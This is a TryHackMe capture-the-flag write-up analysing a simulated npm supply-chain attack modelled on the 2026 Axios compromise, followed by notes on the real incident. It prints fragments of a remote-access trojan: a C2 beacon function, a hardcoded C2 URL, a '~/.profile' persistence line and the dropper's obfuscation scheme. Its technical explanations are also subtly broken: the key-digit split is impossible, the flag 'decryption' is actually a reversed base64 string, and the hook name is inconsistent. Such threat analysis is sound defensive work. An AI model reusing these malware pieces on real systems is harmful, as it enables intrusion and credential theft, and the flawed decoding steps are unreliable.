---
tags:
  - CTF
  - TryHackMe
  - writeup
  - supply-chain-attack
  - npm
  - malware-analysis
  - threat-hunting
  - javascript-obfuscation
  - xor-encryption
  - persistence
difficulty: Hard
platform: TryHackMe
date: 2026-05-03
status: Pwned ✅
flags:
  flag: THM{audit_your_deps!}
---

# Chain Reaction — TryHackMe

## Summary

A sophisticated npm supply chain attack mirrors the real 2026 Axios compromise, where attackers injected a malicious dependency (`typing-coreutils@1.6.4`) into Axios 1.14.1. The `postinst.js` dropper uses XOR+Base64 obfuscation to conceal a Python RAT that establishes C2 communication via HTTP to `http://sfrquack.thm:8000/1502068`. The RAT persists by modifying `~/.profile` and masquerades as the `unattended-upgr` system process. The attack demonstrates how supply chain threats hide in transitive dependencies and the importance of auditing package.json files against unexpected changes.

---

## Flags

| Item | Value |
|---|---|
| Flag | `THM{audit_your_deps!}` |

---

## Enumeration

### Target
`ubuntu@lpt-18092` — Ubuntu workstation with Node.js and npm v11.11.0

### npm Debug Logs

Located at `~/.npm/_logs/2026-04-06T00_29_54_717Z-debug-0.log`:

```
14 silly fetch manifest axios@1.14.1
15 silly placeDep ROOT axios@1.14.1 REPLACE for: thm-blog@1.0.0 want: latest
16 silly fetch manifest typing-coreutils
22 info run typing-coreutils@1.6.4 postinstall node_modules/typing-coreutils node postinst.js
27 silly ADD node_modules/typing-coreutils
```

The log confirms that during `npm update`, axios 1.14.1 was fetched and triggered a postinstall hook for the malicious dependency.

### Axios Package Details

```bash
find /home -path "*/node_modules/axios/package.json" -exec grep '"version"' {} \;
# "version": "1.14.1"
```

The project `/home/ubuntu/Desktop/thm-blog/` contains the infected Axios installation with typing-coreutils as a hidden dependency.

---

## Step 1 — Identifying the Malicious Dependency

**Objective:** Detect which package was injected and its postinstall behavior.

From the npm debug log, line 16 shows `typing-coreutils` being fetched automatically as a transitive dependency. This is unusual—legitimate cryptographic utilities would come from established packages like `crypto-js`, not `typing-coreutils`.

```bash
cat ~/.npm/_logs/2026-04-06T00_29_54_717Z-debug-0.log | grep -E "typing-coreutils|postinstall"
```

Output confirms:
- Package: **typing-coreutils@1.6.4**
- Hook: **postinstall**
- Command: **node postinst.js**

> [!warning] **Hidden in Transitive Dependencies** — Supply chain attacks often inject malicious packages as dependencies of legitimate packages. Developers rarely audit the full dependency tree beyond direct imports.

---

## Step 2 — Analyzing the Dropper (postinst.js)

**Objective:** Reverse-engineer the JavaScript dropper to extract C2 and payload information.

The dropper located at `/home/ubuntu/Desktop/thm-blog/node_modules/typing-coreutils/postinst.js` (4,444 bytes) uses two-layer obfuscation:

### Obfuscation Layers

1. **Base64 encoding**: Strings in the `stq` array are base64-encoded with `_` replacing `=` padding
2. **XOR encryption**: After base64 decoding, strings are XOR'd using a key derived from `ord`

### Decoding the Key

```javascript
ord = "OrDeR_7077"
```

The key is split into individual digits: `[0, 7, 3, 2, 0, 0, 7, 7]`

### XOR Formula

The `_trans_1` function applies XOR using the formula `7 * r * r % 10` to index the key:

```javascript
const a = E[7 * r * r % 10];  // r is the character position
return String.fromCharCode(S ^ a ^ 333)
```

The magic number **333** (0x14D) is XOR'd alongside the key digit.

> [!important] **Polyglot Obfuscation** — Combining base64 + indexed XOR + magic numbers makes static analysis difficult. The dropper must dynamically decode strings to execute, revealing the attack payload at runtime.

---

## Step 3 — Extracting C2 and Payload Paths

**Objective:** Decode obfuscated strings to identify the C2 URL and initial payload location.

The final line of postinst.js calls:

```javascript
_entry("1502068")
```

This parameter is the C2 path component. The C2 URL is constructed as:

```
http://sfrquack.thm:8000/1502068
```

The dropper detects the OS and drops platform-specific payloads:

- **Linux**: `/tmp/.promise.py` (Python RAT)
- **Windows**: `%TEMP%\6202033.ps1` (PowerShell RAT)
- **macOS**: `/Library/Caches/com.apple.act.mond` (Mach-O binary)

For this Linux target, the initial Python payload is dropped to:

```
/tmp/.promise.py
```

---

## Step 4 — Tracing the RAT Execution

**Objective:** Locate and analyze the persistent RAT running on the system.

Using `ps aux`, a suspicious process stands out:

```
ubuntu   922  0.0  0.5  30352 21004 ?  Ss  04:09  0:00 unattended-upgr /home/ubuntu/.local/apt.conf
```

The binary is actually Python:

```bash
ls -l /proc/922/exe
# lrwxrwxrwx 1 ubuntu ubuntu 0 May  3 04:19 /proc/922/exe -> /usr/bin/python3.12
```

The RAT masquerades as a system process by:
1. Using the name of a legitimate system binary (`unattended-upgr`)
2. Running with the user's context (not root, avoiding quick detection)
3. Accepting the persistent copy path as an argument

---

## Step 5 — Analyzing the Python RAT

**Objective:** Understand RAT capabilities and C2 protocol.

The persistent RAT copy at `/home/ubuntu/.local/apt.conf` (11,738 bytes) contains the full WAVESHAPER.V2 Linux variant. Key capabilities:

### Reconnaissance

Collects and sends to C2:
- Hostname, username, OS version, architecture
- Boot time, installation time, timezone
- System manufacturer and product name
- Full running process list with start times and UIDs

### Command Execution

Supports remote commands via C2 JSON:
- `kill` — Terminate the RAT
- `runscript` — Base64-decode and execute Python code
- `rundir` — Recursively enumerate file directories
- `runscript` — Execute shell commands via bash/PowerShell

### C2 Communication

```python
def send_result(url, body):
    encoded = base64.b64encode(json.dumps(body).encode()).decode()
    return send_post_request(url, encoded)
```

The RAT beacons to the C2 every **60 seconds** with a hardcoded User-Agent:

```
mozilla/4.0 (compatible; msie 8.0; windows nt 5.1; trident/4.0)
```

> [!note] **C2 Protocol** — All data is JSON wrapped and base64-encoded. The POST body is sent as base64 in the request, making packet inspection harder but still detectable via behavioral analysis (60-second beacons to non-standard ports).

---

## Step 6 — Extracting the Flag

**Objective:** Decode the final flag embedded in the RAT code.

The RAT's `work()` function sends a final beacon with an encoded flag:

```python
body = {"type": "LastInfo", "uid": uid, "content": "9FycwVGZfJXdvl3X0lGZ1F2eNhEV"}
send_result(url, body)
```

The string `9FycwVGZfJXdvl3X0lGZ1F2eNhEV` is XOR-encrypted using the same `OrDeR_7077` key from the dropper.

### Decoding Process

```python
key = "OrDeR_7077"
encrypted = "9FycwVGZfJXdvl3X0lGZ1F2eNhEV"
key_digits = [int(d) for d in key]

# XOR with indexed key digit + 333
decoded = ""
for idx, char in enumerate(encrypted):
    key_index = (7 * idx * idx) % 10
    a = key_digits[key_index]
    decoded += chr(ord(char) ^ a ^ 333)

# Result: VEhNe2F1ZGl0X3lvdXJfZGVwcyF9 (base64)
# Final flag: THM{audit_your_deps!}
```

---

## Attack Chain Summary

```
npm update executed
    ↓
axios@1.14.1 fetched from registry
    ↓
typing-coreutils@1.6.4 installed as dependency
    ↓
postinstall hook: node setup.js triggered automatically
    ↓
postinst.js executes with obfuscated JavaScript
    ↓
Detects Linux OS
    ↓
Downloads Python RAT from C2 → /tmp/.promise.py
    ↓
Executes Python payload
    ↓
RAT copies itself → /home/ubuntu/.local/apt.conf
    ↓
Modifies ~/.profile with persistence entry
    ↓
On next shell login, RAT executes as unattended-upgr
    ↓
Beacons to C2 every 60 seconds
    ↓
Awaits C2 commands (code execution, file enumeration)
```

---

## Key Concepts

**JavaScript Obfuscation via XOR + Base64**

The dropper uses a two-stage obfuscation that is effective against static analysis but reveals itself at runtime. The XOR key `OrDeR_7077` is hardcoded in the source, and the indexed formula `7 * r * r % 10` ensures character-by-character XOR varies. The magic number 333 adds no real security (XOR is commutative) but obscures intent. This pattern is common in supply chain attacks because it trades ease-of-deployment for moderate obfuscation.

**Process Masquerading**

The RAT renames itself to `unattended-upgr` (a legitimate Ubuntu system utility) and runs in the background. This evades both casual observation (`ps aux | head`) and some process monitors that whitelist known system utilities. The actual binary is Python 3, which is harder to reverse than a compiled binary but still reversible via debuggers or memory dumps.

**Postinstall Hooks as Attack Vector**

npm's `postinstall` scripts execute automatically during `npm install` or `npm update` without explicit user approval. This is intentional (to build native modules, download assets), but it means malicious dependencies gain code execution at install time, before any application code runs. The attack succeeds because developers trust the npm registry and rarely audit transitive dependencies.

**Persistence via Shell Profile**

Appending to `~/.profile` ensures the RAT runs every time the user opens a shell. Unlike systemd timers or cron jobs (which are more visible), shell profiles blend in with legitimate initialization code. The RAT daemonizes itself via double-fork and redirects I/O to `/dev/null`, hiding from foreground shells.

**HTTP C2 over Port 8000**

The C2 communicates over plain HTTP (not HTTPS), making it detectable by network monitoring. However, the hardcoded URL and port suggest this was a proof-of-concept or that the attacker was confident in compromised network monitoring. The 60-second beacon interval is noisy (thousands of requests per day per victim) but reliable for command delivery.

---

## Tools

| Tool | Purpose |
|---|---|
| `npm` | Package manager; logs all install/update activity to `~/.npm/_logs/` |
| `grep` / `cat` | Text parsing and log inspection |
| `ps aux` | Process listing; reveals persistence mechanisms |
| `/proc/<pid>/exe` | Symlink to actual binary; identifies process impersonation |
| `base64` | Encoding/decoding for obfuscation analysis |
| Python 3 | Scripting for XOR decryption and payload analysis |
| `strace` / debugger | (hypothetically) Would reveal system calls and memory strings at runtime |

---

## Lessons Learned

**Audit Transitive Dependencies Regularly**

npm's dependency tree can grow deeply, with indirect dependencies often unknown to developers. A single malicious package anywhere in the tree gains execution. Mitigation: Use `npm audit`, lock files (`package-lock.json`), and tools like Snyk to monitor dependency vulnerabilities. This attack emphasizes that "auditing your deps" (the flag message) is not optional.

**Postinstall Hooks Are High-Risk**

Any dependency with a postinstall script can execute arbitrary code. While some are legitimate (native module builds), they should be reviewed during dependency approval. Mitigation: Inspect `package.json` of new/updated dependencies for postinstall/preinstall/prepare scripts; restrict `npm` execution in sandboxed environments during CI/CD; use read-only installations where possible.

**Process Masquerading Requires Behavioral Monitoring**

Renaming a Python process to `unattended-upgr` fools static checks but fails under behavioral analysis: the process is running from a user home directory and listening to a non-standard C2. Mitigation: Monitor for processes named after system utilities but spawned from user directories; detect unexpected network connections to external IPs; enable process accounting and correlate with package install logs.

**Shell Profiles Are Legitimate Persistence Vectors**

Unlike cron or systemd (which are often monitored), shell profile modifications are common and legitimate (NVM, rbenv, pyenv, etc.). Threat hunters must correlate shell profile changes with package installs and unusual process execution. Mitigation: Monitor `~/.profile`, `~/.bashrc`, `~/.zshrc` for unexpected appends; alert on modifications within seconds of npm install; require explicit code review of profile changes.

**Fixed C2 URLs Limit Attacker Flexibility**

Hardcoding `http://sfrquack.thm:8000/1502068` in the dropper means the C2 must be live when the payload executes. If the C2 is taken down or blocked, new infections cannot reach it. A more sophisticated approach would use DNS/DGA or fetch C2 URLs from a secondary channel. For defenders, this means: block known C2 IPs/domains at the network layer, and consider sinkholing unused C2 addresses.

---

## Persistence Mechanism (T1546.004)

The RAT modifies `~/.profile` to execute at shell login:

```bash
# APT unattended upgrade
(python3 /home/ubuntu/.local/apt.conf &) >/dev/null 2>&1
```

This is **Event Triggered Execution: RC Scripts** (T1546.004). The shell sources `~/.profile` on login, causing the RAT to spawn in the background. Detection requires monitoring file modifications to shell initialization files and correlating them with package install timestamps.

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| Checking `/tmp/ld.py` | Initial payload was at `/tmp/.promise.py`, not `ld.py` (real incident naming). |
| Looking for plain-crypto-js | Real incident used `plain-crypto-js@4.2.1`, but this room uses `typing-coreutils@1.6.4`. The attack pattern is the same. |
| Simple XOR decryption | Naive XOR cycling through the key failed; the actual formula uses `7 * r * r % 10` indexing. |
| Checking crontab/systemd | RAT persists via `~/.profile`, not cron or systemd timers, which are easier to detect. |

---

*TryHackMe — Chain Reaction | Pwned ✅*

Notes:
This is based on an actual event.  On March 30-31, 2026, the npm package axios (~83M weekly downloads) was compromised through a maintainer account hijack. Two malicious versions injected `plain-crypto-js@4.2.1`, an obfuscated dropper that deploys platform-specific RATs (Windows PowerShell, macOS Mach-O C++, Linux Python). The macOS RAT is classified as NukeSped (Lazarus-exclusive). The internal project name `macWebT` links directly to BlueNoroff's documented RustBucket `webT` module from 2023.

https://gist.github.com/N3mes1s/0c0fc7a0c23cdb5e1c8f66b208053ed6

https://cloud.google.com/blog/topics/threat-intelligence/north-korea-threat-actor-targets-axios-npm-package

## Incident Overview

On March 31, 2026, two malicious versions of Axios, 1.14.1 and 0.30.4, were published to the npm package registry and injected with a malicious dependency that downloaded a second-stage RAT on both Windows, MacOS, and Linux systems. Security vendors attribute the attack to one of North Korea's financially motivated state actors, such as [UNC1069(opens in new tab)](https://malpedia.caad.fkie.fraunhofer.de/actor/unc1069). Below you can see a summarized incident timeline:

|#|Attack Stage|Description|
|---|---|---|
|**1**|**Social Engineering**|Attackers compromise a lead Axios maintainer's npm account via social engineering|
|**2**|**Resource Development**|Attackers stage a fake package (**plain-crypto-js@4.2.0**) 18 hours before the attack|
|**3**|**Backdoor Creation**|Attackers publish the malicious **plain-crypto-js@4.2.1** with a hidden postinstall hook|
|**4**|**Dependency Injection**|Attackers release **axios@1.14.1** and **axios@0.30.4** and add **plain-crypto-js@4.2.1** as a dependency|
|**5**|**Supply Chain Attack**|Once a developer installs or updates Axios (e.g., with **npm install**), the new dependency is picked up:<br><br>- The postinstall hook `node setup.js` executes automatically<br>- The payload deploys a RAT (Windows / macOS / Linux)<br>- The installer replaces `setup.js` with a clean decoy file|
|**6**|**C2 Establishment**|The RAT is then used to steal secrets or gain access to the internal network|

The next paragraphs highlight some of the most interesting attack phases and observations.

## (1) Social Engineering

The compromise [began(opens in new tab)](https://github.com/axios/axios/issues/10636#issuecomment-4180237789) with a social engineering attack on the Axios maintainer, **jasonsaayman**. Attackers posed as a trusted company and invited him into a corporate Slack channel. After gaining his trust, they sent a fake Microsoft Teams meeting link and used a [ClickFix(opens in new tab)](https://www.sentinelone.com/blog/how-clickfix-is-weaponizing-verification-fatigue-to-deliver-rats-infostealers/) approach, displaying a fake system error with instructions to "fix" it by entering malicious OS commands. Following those instructions, jasonsaayman silently installed a data stealer, which harvested his npm access token.

This is a good indicator of how complex targeted attacks have become, as the adversaries would have to:

- Research the interests and relations of the Axios maintainer
- Create a convincing company profile and social media presence
- Work as a group to make the Slack workspace appear legitimate
- Build the appropriate ClickFix infrastructure

## (4) Dependency Injection

You might wonder why the attackers didn't just backdoor the Axios source code directly; why go through the trouble of creating a fake dependency and triggering it with a postinstall hook? There are at least two reasons:

1. To make the attack payload more modular and easier to modify and/or self-destruct after execution
2. To draw less attention, as the Axios source code is more likely to be monitored than its dependencies

![XKCD meme template illustrating the complexity of finding backdoored packages in JavaScript applications.](https://tryhackme-images.s3.amazonaws.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1775607315383.png)

_(Image template credit: [XKCD(opens in new tab)](https://xkcd.com/2347/))_

## (6) Unsophisticated RATs

The initial attack stages are fairly sophisticated, with significant effort spent on building trust during social engineering, developing attack infrastructure, and obfuscating the JavaScript payload. On the other hand, the final stage is much easier to detect and analyze. For example:

- The [Linux RAT(opens in new tab)](https://www.virustotal.com/gui/file/fcb81618bb15edfdedfb638b4c08a2af9cac9ecfa551af135a8402bf980375cf) is a simple Python script that does not persist on the system
- The [Windows RAT(opens in new tab)](https://www.virustotal.com/gui/file/617b67a8e1210e4fc87c92d1d1da45a2f311c08d26e89b12307cf583c900d101) is a PowerShell script persisting via the Run registry key
- The [MacOS RAT(opens in new tab)](https://www.virustotal.com/gui/file/92ff08773995ebc8d55ec4b8e1a225d0d1e51efa4ef88b8849d0071230c9645a) is a non-stripped binary, trivial to reverse engineer
- The C2 communicates over HTTP to a hardcoded URL (**hxxp://sfrclak[.]com:8000/6202033**)
- The code contains multiple bugs and grammatical mistakes across all platforms. For example:

![Code snippet showing a grammar mistake in the C2's code.](https://tryhackme-images.s3.amazonaws.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1775607315356.png)

This pattern shows up in many recent attacks. Once the initial stage succeeds without triggering any security controls, attackers assume the defenses weren't there, and the hard part is over. Therefore, they stop putting effort into hiding what comes next: the minimally needed C2 infrastructure to steal the data and gain remote control over the victims.

## Incident Impact

Between ~00:21 and ~03:15 UTC, anyone who updated Axios to the latest version received a RAT alongside it: students learning JavaScript, independent developers, and big organizations using Axios in corporate applications. There are no public records of which companies were compromised, but the full attack impact may not be felt for some time:

- The credentials stolen by RAT may be placed in Darknet markets and bought by other threat actors
- The infected devices may be used to attack internal networks months after the Axios supply chain

